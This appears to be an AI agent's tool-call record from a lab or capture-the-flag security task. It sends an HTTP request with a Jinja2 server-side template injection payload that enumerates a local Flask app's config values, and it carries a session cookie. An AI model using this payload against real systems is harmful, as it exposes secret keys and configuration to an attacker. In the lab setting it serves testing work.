# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; if 200+'1111149' then format access works and braces are in a key name not value; if 200+'49' then format access returns empty for constructed keys, meaning the '{' chars came from key names themselves","directly_call_identifier":"config_value_brace_and_length_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%set t=0%}{%for k in config%}{%set v=(('%(' + k + ')s') % config) ~ ''%}{%for c in v%}{%set t=t+1%}{%endfor%}{%if '{' in v%}{%print(2)%}{%endif%}{%endfor%}{%print(t)%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

